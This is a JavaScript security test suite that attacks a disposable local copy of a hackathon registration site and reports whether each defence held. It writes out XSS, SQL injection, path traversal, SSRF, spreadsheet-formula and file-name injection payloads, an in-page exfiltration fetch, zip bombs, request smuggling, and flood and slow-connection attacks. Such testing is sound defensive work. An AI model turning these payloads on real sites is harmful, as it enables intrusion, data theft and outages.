// Attacks the throwaway copy started by tests/attack.sh. Every line says what was tried and whether the site held.
import { execSync } from 'node:child_process'
import http from 'node:http'
import net from 'node:net'
import { readFileSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { browser, check, result, SITE, sleep } from '../chrome.mjs'

const PORT = Number(new URL(SITE).port), ID = '00000000-0000-4000-8000-000000000000'
const agent = new http.Agent({ keepAlive: true, maxSockets: 400 })
/** One request exactly as given. Never throws: status 0 means the connection was cut. */
const hit = (method, path, { cookie = '', body, ip = '10.0.0.1', headers = {}, type = 'application/json' } = {}) => new Promise((done) => {
  const from = Date.now(), b = body === undefined ? undefined : Buffer.isBuffer(body) ? body : typeof body === 'string' ? body : JSON.stringify(body)
  const r = http.request({ host: '127.0.0.1', port: PORT, method, path, agent, headers: { Host: `localhost:${PORT}`, 'X-Test-IP': ip, Cookie: cookie, ...(b === undefined ? {} : { 'Content-Type': type, 'Content-Length': Buffer.byteLength(b) }), ...headers } }, (w) => {
    const parts = []; w.on('data', (x) => parts.push(x)); const end = () => { const raw = Buffer.concat(parts); let json; try { json = JSON.parse(raw) } catch { json = null } done({ status: w.statusCode, headers: w.headers, raw, text: raw.toString(), json, ms: Date.now() - from }) }; w.on('end', end); w.on('error', end)
  })
  r.setTimeout(20000, () => r.destroy()); r.on('error', () => done({ status: 0, headers: {}, raw: Buffer.alloc(0), text: '', json: null, ms: Date.now() - from })); r.end(b)
})
const enter = async (email, name = email.split('.')[0]) => (await hit('POST', '/api/auth/test', { body: { email, name } })).headers['set-cookie'][0].split(';')[0]
const only = process.argv[2]
const part = async (name, f) => { if (only && only !== name) return; console.log(`\n${name}`); try { await f() } catch (e) { check(`${name} ran to the end`, false, e.stack) } }
for (let i = 0; i < 50 && (await hit('GET', '/api/health')).status !== 200; i++) await sleep(200)

// ---- the event under attack
const XSS = ['<img src=x onerror=window.pwn=1>', '"><script>window.pwn=1</script>', "'><svg onload=window.pwn=1>"], X = XSS[0]
const chief = await enter('admin.test@vit.ac.in', X); await hit('PUT', '/api/admin/people/role', { cookie: chief, body: { email: 'files.test@vit.ac.in', role: 'admin' } })
const filer = await enter('files.test@vit.ac.in'), jc = await enter('judge.test@vit.ac.in', X), screen = await enter('display.test@vit.ac.in', X)
const a = await enter('ann.test@vitstudent.ac.in', '=HYPERLINK("http://evil.example","x")'), b = await enter('bob.test@vitstudent.ac.in', X)
const at = (s) => new Date(Date.now() + s * 1000).toISOString(), need = async (m, p, body, cookie = chief) => { const r = await hit(m, p, { cookie, body }); if (r.status !== 200) throw new Error(`${m} ${p}: ${r.status} ${r.text}`); return r.json }
await need('PUT', '/api/admin/event', { registration_opens_at: at(-3600), registration_closes_at: at(86400), open_text: X, closed_text: X, bar_text: XSS.join(' '), bar_on: true, queries: [{ name: X, phone: '98765 43210', email: 'a@example.com' }] })
await need('POST', '/api/admin/content/tracks', { name: X, summary: XSS.join(' '), published: true })
const track = (await need('GET', '/api/admin/content', undefined)).tracks[0].id
await need('POST', '/api/admin/content/statements', { track_id: track, title: X, body: XSS.join('\n'), published: true })
await need('POST', '/api/admin/content/timeline', { title: X, detail: X, starts_at: at(3600), published: true })
await need('POST', '/api/admin/content/faq', { question: X, answer: XSS.join('\n'), published: true })
const st = (await need('GET', '/api/admin/content', undefined)).statements[0].id
await need('PUT', '/api/admin/rounds/0', { name: 'Round <b>0</b>', opens_at: at(-60), closes_at: at(7200), fields: [{ key: 'ppt', label: X, kind: 'drive', required: true }], disqualify_late: false, template_id: null })
await need('PUT', '/api/admin/rounds/0/note', { note: [{ s: [{ t: XSS.join(' '), b: true, z: 'x' }] }, { li: true, s: [{ t: X }] }] })
await need('PUT', '/api/me/profile', { gender: 'woman', reg_no: '24ATK0001', phone: '9876543210' }, a); await need('PUT', '/api/me/profile', { gender: 'man', reg_no: '24ATK0002', phone: '9876543210' }, b)
await need('POST', '/api/team', { name: 'TARGET', statement_id: st }, a)
const mine = (await need('GET', '/api/team', undefined, a)).team

await part('open-endpoints', async () => {
  const list = [...readFileSync(new URL('../../backend/app_test.go', import.meta.url), 'utf8').matchAll(/^\t"(\w+) (\/api\S+)": +"([a-z ]+)",/gm)].map((m) => ({ method: m[1], path: m[2].replace('{id}', ID).replace('{kind}', 'faq').replace('{n}', '0').replace('{what}', 'registrations').replace('{font}', 'lora-r').replace('{pack}', 'merged'), may: m[3] }))
  const shut = list.filter((x) => x.may !== 'anyone'), open = []
  for (const x of shut) { const r = await hit(x.method, x.path, { body: x.method === 'GET' ? undefined : '{}' }); if (r.status !== 401) open.push(`${x.method} ${x.path} ${r.status}`) }
  check(`all ${shut.length} private endpoints refuse strangers`, shut.length > 60 && !open.length, open.join(', '))
  console.log(`      open to anyone, on purpose: ${list.filter((x) => x.may === 'anyone').map((x) => x.path).join(' ')}`)
  const crossed = []
  for (const [role, c] of [['participant', b], ['judge', jc], ['display', screen]]) for (const x of shut.filter((x) => !x.may.split(' ').includes(role))) { const r = await hit(x.method, x.path, { cookie: c, body: x.method === 'GET' ? undefined : '{}' }); if (r.status !== 403) crossed.push(`${role} ${x.method} ${x.path} ${r.status}`) }
  check('no role reaches another role\'s endpoints', !crossed.length, crossed.join(', '))
  const odd = []
  for (const p of ['/api/admin/people/', '/api//admin/people', '/api/./admin/people', '/api/admin/../admin/people', '/api/%61dmin/people', '/API/admin/people', '/api/admin/people;x=1', '/api/admin/people%00', '/api/admin%2fpeople', '/api/admin/people?role=admin', '/api/me/../admin/people']) for (const c of ['', b]) { const r = await hit('GET', p, { cookie: c }); if (r.text.includes('@vit')) odd.push(p) }
  for (const m of ['HEAD', 'OPTIONS', 'PATCH', 'TRACE', 'PROPFIND', 'FOO']) { const r = await hit(m, '/api/admin/people', { cookie: b }); if (r.status < 400) odd.push(m) }
  for (const h of ['X-HTTP-Method-Override', 'X-Original-URL', 'X-Rewrite-URL', 'X-Forwarded-User', 'X-Role', 'X-Admin']) { const r = await hit('GET', '/api/me', { headers: { [h]: '/api/admin/people' } }); if (r.text.trim() !== 'null') odd.push(h) }
  check('spelling the address differently gets nowhere', !odd.length, odd.join(', '))
  const leaks = []
  for (const p of ['/.git/config', '/.env', '/backend/main.go', '/deploy/secrets/redis_url', '/..%2f..%2fetc/passwd', '/assets/..%2f..%2f..%2fetc/passwd', '/assets/../../etc/caddy/Caddyfile', '/api/debug/vars', '/api/debug/pprof/', '/server-status', '/assets/index.js.map', '/package.json']) { const r = await hit('GET', p); if (/root:|\[core\]|redis:\/\/|package main|sourcesContent|reverse_proxy|"dependencies"/.test(r.text)) leaks.push(p) }
  check('no private file or source code can be read', !leaks.length, leaks.join(', '))
})

await part('sessions', async () => {
  const [name, value] = b.split('='), flip = (s) => (s[0] === 'A' ? 'B' : 'A') + s.slice(1), bad = []
  for (const v of [flip(value), value.slice(0, 42), value + 'A', 'A'.repeat(43), "' OR '1'='1", ID, 'admin', btoa('{"role":"admin"}')]) if ((await hit('GET', '/api/me', { cookie: `${name}=${v}` })).text.trim() !== 'null') bad.push(v)
  check('forged and altered sessions are nobody', !bad.length, bad.join(', '))
  const c = await enter('cat.test@vitstudent.ac.in'), copy = c; await hit('POST', '/api/auth/sign-out', { cookie: c, body: {} })
  check('a stolen copy stops working after sign-out', (await hit('GET', '/api/me', { cookie: copy })).text.trim() === 'null')
  const raw = (await hit('POST', '/api/auth/test', { body: { email: 'cat.test@vitstudent.ac.in', name: 'c' } })).headers['set-cookie'][0]
  check('scripts cannot read the cookie, and other sites cannot send it', /HttpOnly/i.test(raw) && /SameSite=Lax/i.test(raw), raw.replace(/=[^;]+/, '=...'))
  const bad2 = []
  for (const headers of [{ Origin: 'https://evil.example' }, { Origin: 'null' }, { 'Sec-Fetch-Site': 'cross-site' }, { Origin: 'http://localhost.evil.example' }]) { const r = await hit('POST', '/api/team/leave', { cookie: a, body: '{}', headers }); if (r.status !== 403) bad2.push(JSON.stringify(headers) + r.status) }
  for (const type of ['text/plain', 'application/x-www-form-urlencoded', 'multipart/form-data']) { const r = await hit('POST', '/api/team/leave', { cookie: a, body: '{}', type }); if (r.status !== 400) bad2.push(type) }
  check('another website cannot act for a signed-in person', !bad2.length, bad2.join(', '))
  check('and cannot read answers', !(await hit('GET', '/api/me', { cookie: a, headers: { Origin: 'https://evil.example' } })).headers['access-control-allow-origin'])
  const away = []
  for (const n of ['https://evil.example', '//evil.example', '/\\evil.example', '/%0d%0aSet-Cookie:x=1', 'javascript:alert(1)', '/a?x=//evil']) { const r = await hit('GET', '/api/auth/google?next=' + encodeURIComponent(n)); const flow = r.headers['set-cookie']?.[0].split('=')[1].split(';')[0]; if (r.headers['set-cookie']?.length > 1 || (flow && Buffer.from(flow, 'base64url').toString().includes('evil'))) away.push(n) }
  check('sign-in cannot send people to another website', !away.length, away.join(', '))
  for (const q of ['?code=x&state=y', '?error=access_denied', '']) { const r = await hit('GET', '/api/auth/google/callback' + q); if (r.headers.location !== '/sign-in?problem=google_failed') check('a made-up Google answer is refused', false, r.headers.location) }
})

await part('taking-over', async () => {
  const bad = [], t = (await need('GET', '/api/admin/teams/' + (await need('GET', '/api/admin/rounds/0/teams', undefined))[0].id, undefined))
  const tries = [['PUT', '/api/me/profile', { gender: 'man', reg_no: '24ATK0009', phone: '9876543210', role: 'admin' }], ['PUT', '/api/me/profile', { gender: 'man', reg_no: '24ATK0001', phone: '9876543210' }], ['DELETE', `/api/team/members/${mine.members[0].id}`, {}], ['PUT', '/api/team/statement', { statement_id: st }], ['PUT', '/api/team/rounds/0', { description: 'x', links: {}, team: t.id }], ['GET', '/api/me/certificates/participation'], ['GET', `/api/me/certificates/${ID}`], ['GET', '/api/rounds/0/template'], ['POST', '/api/team', { name: 'TARGET', statement_id: st }], ['POST', '/api/team', { name: 'OTHER', statement_id: st, lead_id: mine.members[0].id }]]
  for (const [m, p, body] of tries) { const r = await hit(m, p, { cookie: b, body }); if (r.status < 400) bad.push(`${m} ${p} ${JSON.stringify(body)}`) }
  for (const [p, body] of [['/api/judge/score', { team: t.id, marks: { a: 1 }, comment: '', save: true }], ['/api/judge/freeze', {}], ['/api/score/correct', { round: 0, team: t.id, judge: ID, marks: { a: 1 }, comment: '', password: 'x' }]]) { const r = await hit('PUT', p, { cookie: jc, body }); if (r.status < 400) bad.push(p) }
  check('nobody can change another person\'s team, marks or role', !bad.length, bad.join('\n'))
  check('the team is untouched', JSON.stringify((await need('GET', '/api/team', undefined, a)).team) === JSON.stringify(mine))
  let got = 0, slow = 0
  await Promise.all(Array.from({ length: 200 }, (_, i) => hit('POST', '/api/team/join', { cookie: b, body: { code: i.toString(36).toUpperCase().padStart(8, 'Z').replace(/[01]/g, '2') } }).then((r) => { if (r.status === 200) got++; if (r.status === 429) slow++ })))
  check('guessing team codes is stopped after 10 a minute', got === 0 && slow >= 185, `${got} joined, ${slow} slowed`)
})

const SQL = ["' OR '1'='1", "'; drop table app.users; --", "1); select pg_sleep(5); --", "' UNION SELECT password_hash FROM app.vault --", '\\', '%', '$1', '\u0000', '\ud800', "'||(select current_user)||'"]
await part('sql-injection', async () => {
  const people = (await hit('GET', '/api/admin/people', { cookie: chief })).json, before = people.total ?? people.count, bad = [], own = await enter('sam.test@vitstudent.ac.in') // the guesses above used up the others' changes
  const look = (what, r) => { if (r.status >= 500 || r.status === 429 || r.status === 0 || r.ms > 4000 || /syntax|pgx|SQLSTATE|relation|postgres/i.test(r.text)) bad.push(`${what}: ${r.status} ${r.ms}ms ${r.text.slice(0, 80)}`) }
  for (const s of SQL) {
    const e = encodeURIComponent(s.isWellFormed() ? s : 'x')
    for (const p of [`/api/admin/people?search=${e}`, `/api/admin/people?role=${e}`, `/api/admin/people?after=${e}`, `/api/admin/log?before=${e}`, `/api/admin/teams/${e}`, `/api/admin/rounds/${e}/teams`, `/api/admin/export/${e}`, `/api/admin/certificates/${e}/people`, `/api/admin/export/all?round=${e}`]) look(p, await hit('GET', p, { cookie: chief }))
    for (const [m, p, body, c] of [['POST', '/api/team/join', { code: s }, a], ['PUT', '/api/me/profile', { gender: s, reg_no: s, phone: '9876543210' }, own], ['PUT', '/api/me/profile', { gender: 'man', reg_no: '24ATK0077', phone: s }, own], ['PUT', '/api/team/hardware', { items: [{ name: s, quantity: 1 }] }, a], ['POST', '/api/team', { name: s, statement_id: s }, own], ['PUT', '/api/admin/people/role', { email: s, role: s }, chief], ['POST', '/api/admin/content/faq', { question: s, answer: s, published: false }, chief], ['PUT', '/api/admin/order/faq', { ids: [s] }, chief], ['POST', '/api/admin/teams', { name: s, statement_id: s, members: [{ email: s }] }, chief], ['PUT', '/api/admin/rounds/0/note', { note: s }, filer], ['PUT', '/api/admin/winners', [{ track: s, rank: s, title: s, team: s }], filer], ['PUT', '/api/admin/rounds/0', { name: s, fields: [], submitted_only: s }, filer], ['PUT', '/api/admin/rounds/0/move', { team: s, panel: s, before: s }, filer], ['PUT', '/api/team/rounds/0', { description: s, links: { ppt: s } }, a]]) look(`${m} ${p} ${s}`, await hit(m, p, { cookie: c, body }))
    await sleep(1000) // under the 60 changes a minute one person may make
  }
  for (const body of ['', '{', '[]', 'null', '1', '{"a":'.repeat(3000), '{"question":1,"answer":[]}', '[' .repeat(60000)]) look(`broken body ${body.slice(0, 12)}`, await hit('POST', '/api/admin/content/faq', { cookie: filer, body }))
  check('no injected SQL runs, and no error shows its insides', !bad.length, bad.join('\n'))
  const after = (await hit('GET', '/api/admin/people', { cookie: chief })).json
  check('nothing was lost', (after.total ?? after.count) >= before, `${before} to ${after.total ?? after.count}`)
})

await part('script-injection', async () => {
  const [guest, student, admin] = await Promise.all([browser('guest', 1200, 800, false), browser('student', 390, 800, true), browser('admin', 1300, 900, false)]), hurt = [], seen = []
  await Promise.all([student.go('/').then(() => student.enter('ann.test@vitstudent.ac.in')), admin.go('/').then(() => admin.enter('admin.test@vit.ac.in'))])
  const visit = async (x, name, paths) => { for (const p of paths) { await x.go(p); await sleep(400); await x.run(() => document.querySelectorAll('details').forEach((d) => { d.open = true })); const r = await x.run(() => [window.pwn, document.querySelectorAll('img[src="x"], svg[onload], [onerror]').length, document.body.innerText.includes('onerror=')]); if (r[0] || r[1]) hurt.push(`${name} ${p}`); if (r[2]) seen.push(p) } }
  await Promise.all([visit(guest, 'guest', ['/', '/problem-statements', '/timeline', '/faq', '/team', '/sign-in?problem=' + encodeURIComponent(X), '/sign-in?next=' + encodeURIComponent('javascript:window.pwn=1')]), visit(student, 'student', ['/dashboard', '/my-team', '/register']), visit(admin, 'admin', ['/admin', '/admin/people', '/admin/content', '/admin/rounds', '/admin/teams', '/admin/panels', '/admin/marks', '/admin/winners', '/admin/certificates', '/admin/safety', '/admin/log', '/display'])])
  check(`scripts planted in every text field never run on 21 pages`, !hurt.length, hurt.join(', ')); check('they show as plain text instead', seen.length >= 6, seen.join(', '))
  const last = await guest.run(async () => {
    const s = document.createElement('script'); s.textContent = 'window.inline=1'; document.body.append(s)
    const d = document.createElement('div'); d.innerHTML = '<img src=x onerror="window.attr=1">'; document.body.append(d)
    const far = document.createElement('script'); far.src = 'https://example.com/x.js'; const farBlocked = new Promise((r) => { far.onerror = () => r(true); far.onload = () => r(false) }); document.body.append(far)
    const evil = await new Promise((r) => setTimeout(() => { try { new Function('return 1')(); r(true) } catch { r(false) } }, 50)) // later, since the test's own calls are let through
    const sent = await fetch('https://example.com/steal').then(() => true, () => false); await new Promise((r) => setTimeout(r, 500))
    return { inline: !!window.inline, attr: !!window.attr, evil, sent, far: !(await farBlocked) }
  })
  check('even code already inside the page is blocked from running or sending data out', !Object.values(last).some(Boolean), JSON.stringify(last))
  for (const x of [guest, student, admin]) x.close()
  const links = []
  for (const l of ['javascript:alert(1)', 'http://169.254.169.254/latest/meta-data', 'https://169.254.169.254/x', 'https://localhost/x', 'https://redis:6379/x', 'https://drive.google.com.evil.example/x', 'https://drive.google.com@evil.example/x', 'https://evil.example#drive.google.com', 'file:///etc/passwd', 'https://drive.google.com:8443/x', 'https://docs.google.com/"><script>']) { const r = await hit('PUT', '/api/team/rounds/0', { cookie: a, ip: '10.0.0.7', body: { description: Array(120).fill('word').join(' '), links: { ppt: l } } }); if (r.status !== 422) links.push(`${l} ${r.status}`) }
  check('links cannot reach inside the server or carry scripts', !links.length, links.join(', '))
})

await part('files', async () => {
  const dir = tmpdir(), up = (body, name = 'a.pptx') => hit('POST', '/api/admin/files?name=' + encodeURIComponent(name), { cookie: filer, body, type: 'application/octet-stream' }), bad = []
  const py = (code, out) => { execSync(`python3 -I -c '${code}' ${out}`); return readFileSync(out) }
  const bomb = py('import sys,zipfile\nz=zipfile.ZipFile(sys.argv[1],"w",zipfile.ZIP_DEFLATED)\nz.writestr("ppt/presentation.xml",b"<p/>")\nfor i in range(40): z.writestr("ppt/slides/slide%d.xml"%i,b"<a>"+b" "*30000000)', join(dir, 'bomb.pptx'))
  const macro = py('import sys,zipfile\nz=zipfile.ZipFile(sys.argv[1],"w")\nz.writestr("ppt/presentation.xml",b"x")\nz.writestr("ppt/vbaProject.bin",b"x")', join(dir, 'macro.pptx'))
  const pic = py('import sys,zlib,struct\nc=lambda t,d: struct.pack(">I",len(d))+t+d+struct.pack(">I",zlib.crc32(t+d))\nopen(sys.argv[1],"wb").write(b"\\x89PNG\\r\\n\\x1a\\n"+c(b"IHDR",struct.pack(">IIBBBBB",60000,60000,8,2,0,0,0))+c(b"IDAT",zlib.compress(b"\\0"*1000000))+c(b"IEND",b""))', join(dir, 'huge.png'))
  for (const [what, body, name] of [['HTML', '<script>alert(1)</script>', 'a.html'], ['SVG', '<svg onload=alert(1)>', 'a.svg'], ['a program', Buffer.from('4d5a9000', 'hex'), 'a.exe'], ['a script named .png', '#!/bin/sh\nid', 'a.png'], ['macros', macro, 'a.pptx'], ['a picture bomb', pic, 'a.png'], ['nothing', '', 'a.pdf']]) { const r = await up(body, name); if (r.status !== 422) bad.push(`${what} ${r.status}`) }
  const large = await up(Buffer.alloc(17 << 20, 65), 'a.pdf'); if (![413, 0].includes(large.status)) bad.push(`17 MB ${large.status}`)
  check('harmful files are refused', !bad.length, bad.join(', '))
  const r = await up(bomb), id = r.json?.id ?? r.json, from = Date.now(), h = typeof id === 'string' ? await hit('GET', `/api/admin/files/${id}/headings`, { cookie: chief }) : null
  check(`a zip that unpacks to 1.2 GB does no harm (${(bomb.length / 1e6).toFixed(1)} MB sent, ${Date.now() - from} ms, answer ${h?.status ?? r.status})`, (h?.status ?? r.status) < 500 && Date.now() - from < 10000 && (await hit('GET', '/api/health')).status === 200, h?.text ?? r.text)
  const full = py('import sys,zipfile\nz=zipfile.ZipFile(sys.argv[1],"w",zipfile.ZIP_DEFLATED)\nz.writestr("ppt/presentation.xml",b"<p/>")\nx=b"<a><sp><t>"+b"a"*4190000+b"</t></sp></a>"\nfor i in range(300): z.writestr("ppt/slides/slide%d.xml"%(i+1),x)', join(dir, 'full.pptx'))
  const f = await up(full), t0 = Date.now(), all = await Promise.all(Array.from({ length: 20 }, () => hit('GET', `/api/admin/files/${f.json?.id ?? f.json}/headings`, { cookie: chief })))
  const used = execSync("docker stats --no-stream --format '{{.MemUsage}}' yantra2027-attack-api-1 yantra2027-attack-api-2").toString().split('\n').filter(Boolean).map((x) => x.split(' ')[0])
  check(`20 readings at once of slides that unpack to 1.2 GB each are refused (${(full.length / 1e6).toFixed(1)} MB sent, ${Date.now() - t0} ms, memory after: ${used.join(' and ')})`, all.every((r) => r.status === 422) && used.every((x) => !x.includes('GiB') && parseFloat(x) < 600), all.map((r) => r.status).join(' '))
  await enter('ann.test@vitstudent.ac.in', '=HYPERLINK("http://evil.example","x")')
  const xlsx = join(dir, 'attack.xlsx'), e = await hit('GET', '/api/admin/export/registrations', { cookie: filer }); writeFileSync(xlsx, e.raw)
  check('a name like =HYPERLINK(...) is text in Excel, not a formula', e.status === 200 && !/<f[ >]/.test(execSync(`unzip -p ${xlsx} 'xl/worksheets/*.xml'`).toString()) && execSync(`unzip -p ${xlsx} xl/sharedStrings.xml`).toString().includes('HYPERLINK'))
  const n = await up('%PDF-1.4 x', '../../etc/x\r\nSet-Cookie: a=b.pdf'); check('a file name cannot add headers or leave its folder', n.status === 200 && !n.headers['set-cookie'])
})

await part('password-guessing', async () => {
  await hit('POST', '/api/admin/password', { cookie: chief, body: { email: 'safe@example.com', password: 'a long password 1' } })
  const id = (await need('GET', '/api/admin/rounds/0/teams', undefined))[0].id
  const storm = async () => { const n = {}; await Promise.all(Array.from({ length: 60 }, (_, i) => hit('POST', `/api/admin/teams/${id}/delete`, { cookie: chief, body: { password: `guess ${i}`, code: '' } }).then((r) => { n[r.status] = (n[r.status] ?? 0) + 1 }))); return n }
  let n = await storm(); check('the correction password allows 10 guesses in 15 minutes', (n[403] ?? 0) <= 10 && n[429] >= 48 && !n[200], JSON.stringify(n))
  execSync('docker stop -t 1 yantra2027-attack-redis-1', { stdio: 'ignore' }); await sleep(61000 - (Date.now() % 60000)) // a new minute, so only the 15-minute limit is left
  n = await storm(); const m = await storm(); check('and still does without Redis, as on the live site', (n[403] ?? 0) + (m[403] ?? 0) <= 10 * 2 && !m[403] && !n[200], JSON.stringify([n, m]))
  execSync('docker start yantra2027-attack-redis-1', { stdio: 'ignore' }); await sleep(3000)
  check('the team is still there', (await need('GET', '/api/admin/rounds/0/teams', undefined)).some((t) => t.id === id))
})

// ---- floods. While each one runs, ordinary visitors from other addresses keep using the site.
const flood = async (what, seconds, attack, most = 1000) => {
  let on = true; const seen = [], stop = Date.now() + seconds * 1000
  const people = await Promise.all(Array.from({ length: 12 }, (_, i) => enter(`visitor${i}.test@vitstudent.ac.in`)))
  const visitors = (async () => { let i = 0; while (on) { const ip = `172.16.${(i >> 8) & 255}.${i++ & 255}`; seen.push(...await Promise.all([hit('GET', '/', { ip }), hit('GET', '/api/content', { ip }), hit('GET', '/api/team', { ip, cookie: people[i % 12] })])); await sleep(100) } })()
  const n = await attack(() => Date.now() < stop); on = false; await visitors
  const ok = seen.filter((r) => r.status === 200).length, ms = seen.map((r) => r.ms).sort((x, y) => x - y), p95 = ms[Math.floor(ms.length * 0.95)]
  check(`${what}: visitors carry on (${ok} of ${seen.length} served, 95 in 100 within ${p95} ms)`, ok >= seen.length * 0.99 && p95 < most, `${seen.length - ok} failed`); console.log(`      the attack: ${n}`)
}
const pour = (workers, make) => async (on) => { const n = {}; await Promise.all(Array.from({ length: workers }, async (_, w) => { for (let i = 0; on(); i++) { const r = await hit(...make(w, i)); n[r.status] = (n[r.status] ?? 0) + 1; if (r.status === 0) await sleep(20) } })); return Object.entries(n).map(([k, v]) => `${v} answered ${k === '0' ? 'by cutting the connection' : k}`).join(', ') }
await part('floods', async () => {
  await flood('one computer flooding', 8, pour(150, () => ['GET', '/api/content', { ip: '6.6.6.6' }]))
  check('that computer is then blocked', (await hit('GET', '/api/content', { ip: '6.6.6.6' })).status === 429)
  check('but people signed in behind the same address carry on', (await Promise.all(Array.from({ length: 20 }, () => hit('GET', '/api/team', { ip: '6.6.6.6', cookie: a })))).every((r) => r.status === 200))
  const broken = () => new Promise((done) => { const s = net.connect(PORT, '127.0.0.1', () => s.write(`POST /api/auth/sign-out HTTP/1.1\r\nHost: localhost:${PORT}\r\nX-Test-IP: 6.6.6.7\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\n\r\nZZ\r\nbroken\r\n`)); s.resume(); s.on('error', () => {}); s.on('close', () => done()); setTimeout(() => s.destroy(), 1000) })
  await flood('broken requests that used to make the site look down', 8, async (on) => { let n = 0; await Promise.all(Array.from({ length: 10 }, async () => { while (on()) { await broken(); n++; await sleep(50) } })); return `${n} broken requests` })
  await flood('3,000 computers flooding together', 10, pour(200, (w, i) => ['GET', i % 3 ? '/api/content' : '/', { ip: `7.${w}.${i % 15}.1` }]))
  await flood('fake sign-ins and searches from many computers', 8, pour(100, (w, i) => i % 2 ? ['GET', '/api/admin/people?q=a', { ip: `8.${w}.1.1`, cookie: `yantra_session=${String(w * 1e6 + i).padStart(43, 'A')}` }] : ['GET', '/api/auth/google', { ip: `8.${w}.1.1` }]))
  await flood('a student sending changes nonstop', 6, pour(40, (_, i) => ['PUT', '/api/me/profile', { ip: '9.9.9.9', cookie: b, body: { gender: 'man', reg_no: `24ATK1${String(i % 1000).padStart(3, '0')}`, phone: '9876543210' } }]))
  await flood('an admin account making Excel files nonstop', 8, pour(30, () => ['GET', '/api/admin/export/all', { ip: '9.9.9.8', cookie: chief }]), 2000)
  await flood('huge bodies', 6, pour(30, (w) => ['POST', '/api/team/join', { ip: `9.8.${w}.1`, cookie: b, body: Buffer.alloc(900000, 65) }]))
})

await part('slow-connections', async () => {
  const hold = (count, first, drip) => async (on) => {
    let open = 0, cut = 0; const all = []
    for (let i = 0; i < count; i++) { const s = net.connect(PORT, '127.0.0.1'); all.push(s); s.resume(); s.on('connect', () => { open++; s.write(first) }); s.on('error', () => {}); s.on('close', () => { cut++ }); if (i % 100 === 99) await sleep(20) }
    while (on()) { await sleep(2000); for (const s of all) if (!s.destroyed) s.write(drip) }
    const left = all.filter((s) => !s.destroyed).length; for (const s of all) s.destroy(); return `${open} opened, ${open - left} cut off by the site`
  }
  const cutAll = (f) => async (on) => { const r = await f(on), [open, cut] = r.match(/\d+/g).map(Number); check('the site cuts slow connections off', cut >= open * 0.95, r); return r }
  await Promise.all([flood('1,500 connections that never finish asking', 16, cutAll(hold(1500, `GET / HTTP/1.1\r\nHost: localhost:${PORT}\r\n`, 'X-a: b\r\n'))), flood('500 uploads sent a letter at a time', 66, cutAll(hold(500, `POST /api/team/join HTTP/1.1\r\nHost: localhost:${PORT}\r\nX-Test-IP: 5.5.5.5\r\nContent-Type: application/json\r\nContent-Length: 5000\r\n\r\n{`, ' ')))])
  const raw = (text) => new Promise((r) => { const s = net.connect(PORT, '127.0.0.1', () => s.write(text)); let t = ''; s.on('data', (d) => { t += d }); s.on('close', () => r(t)); s.on('error', () => r(t)); setTimeout(() => s.destroy(), 1500) })
  const two = await raw(`POST /api/auth/sign-out HTTP/1.1\r\nHost: localhost:${PORT}\r\nX-Test-IP: 4.4.4.4\r\nContent-Type: application/json\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /api/admin/people HTTP/1.1\r\nHost: x\r\n\r\n`)
  check('a request hidden inside another reaches nothing', !two.includes('@vit'), two.slice(0, 200))
})
check('the site is healthy after all of it', (await hit('GET', '/api/health')).status === 200 && (await hit('GET', '/api/content', { ip: '172.20.0.1' })).status === 200)
const fault = execSync('docker logs yantra2027-attack-api-1 2>&1 | grep -cE "panic|SQLSTATE (42|XX)" || true').toString().trim(); check('no crash in the server\'s own log', fault === '0', fault)
const restarts = execSync("docker inspect -f '{{.RestartCount}}' yantra2027-attack-api-1 yantra2027-attack-web-1 yantra2027-attack-db-1").toString().trim().split('\n').join(); check('nothing had to restart', restarts === '0,0,0', restarts)
console.log(result.bad ? `\n${result.bad} FAILED` : '\nThe site held against everything.'); process.exit(result.bad ? 1 : 0)
